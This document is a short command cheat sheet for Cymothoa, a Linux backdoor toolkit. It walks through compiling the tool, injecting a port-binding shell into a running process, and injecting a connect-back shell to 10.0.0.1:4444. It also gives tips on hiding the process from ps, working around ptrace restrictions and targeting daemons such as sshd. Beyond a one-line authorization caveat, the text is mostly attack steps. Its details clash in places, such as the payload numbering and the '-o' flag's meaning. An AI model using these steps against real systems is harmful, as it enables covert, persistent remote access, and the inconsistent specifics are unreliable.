# Introduction

+ Cymothoa is a Linux backdoor toolkit that infects running processes via thread injection.
+ Instead of writing a file, it hijacks a legitimate process and injects its payload as new threads.
+ Payload IDs (-s) control the behavior: port-binding, remote-shells, time/droppers, etc.
+ Useful when you want to keep a backdoor stylized inside an already-trusted process.

# Commands

1. **Download and compile:**
```bash
$ git clone https://github.com/jorpic/cymothoa.git
$ cd cymothoa && gcc -Wall ./cymothoa.c -o ./cymothoa -lstl -lpthread
```

2. **List available payloads:**
```bash
$ ./cymothoa -S
```
+ Print the payload ID table: e.g., 0 = port binding fork, 1 = reverse shell, 4 = shell exec.

3. **Inject payload #1 (port bind) into a running process:**
```bash
$ ./cymothoa -p 1234 -s 1 -o 8080
```
+ `-p` is the PID of the target process, `-s` the payload ID, `-o` the port or host arg.

4. **Verify the shell is listening and connect:**
```bash
$ nc 127.0.0.1 8080
```

5. **Inject an externally-callable shell in a process while hiding:**
```bash
$ ./cymothoa -p 1234 -s 5 -o 10.0.0.1 -y 4444 -z
```
+ `-y` sets the remote port, `-z` sets the fork delay, `-o` sets the LHOST.

## Options

+ `-p` PID of the process to infect (must be ptrace-able — usually yours or root-owned).
+ `-s` payload ID number; use `-S` to list the catalog.
+ `-o` first argument: usually the bind port or the connect-back IP.
+ `-y` second argument: usually the reverse target port.
+ `-z` optional timing (seconds) to delay the payload execution after injection.
+ `-H` hide the process from `ps` output (or use LD_PRELOAD tricks — limited in modern Linux).

## Notes

+ Authorization: process injection backdoors are offensive — only on systems you are authorized to test.
+ Kali install: `apt install cymothoa` — may need to build from source on newer Kali.
+ Arch: `yay -S cymothoa` from the AUR; gcc and `libseccomp` development headers help.
+ Modern hardened kernels with Yama ptrace_scope=1 restrict injection to your own children; run as root or use the target user.
+ Injection works best on long-running daemons (httpd, sshd clones) that will not notice new threads.
+ Each process can be injected multiple times but may become unstable; test in a sandbox first.
